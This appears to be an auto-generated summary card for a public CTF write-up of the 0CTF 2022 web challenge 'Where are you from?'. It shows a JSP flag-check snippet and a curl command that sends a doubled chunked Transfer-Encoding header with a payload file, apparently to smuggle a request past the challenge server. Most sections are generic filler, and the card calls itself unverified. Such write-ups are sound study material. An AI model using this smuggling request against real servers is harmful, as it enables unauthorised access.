# Where are you from?

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-62184141EDE54BF3`
> Repository: perfectblue/ctf-writeups
> Original path: 2022/0ctf-2022/where_are_you_from/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/0ctf-2022/where_are_you_from/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2022
**Difficulty:** 

## Description

Public 2022 write-up for Where are you from?.

## Concept

Public 2022 write-up for Where are you from?.

## Objective

Reproduce the documented solution for Where are you from? and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
<%
    String remote_addr = request.getRemoteAddr();
    if (remote_addr.equals("{target_ip}")){
        String flag = System.getenv("flag");
        out.println(flag);
    }else {
        out.print(remote_addr);
    }

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl -vvv http://{target_ip}:32512/ctf/ -u "username:password" -H 'Transfer-Encoding: chunked, chunked'  --data-binary @payload2
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2022/0ctf-2022/where_are_you_from/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2022/0ctf-2022/where_are_you_from/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
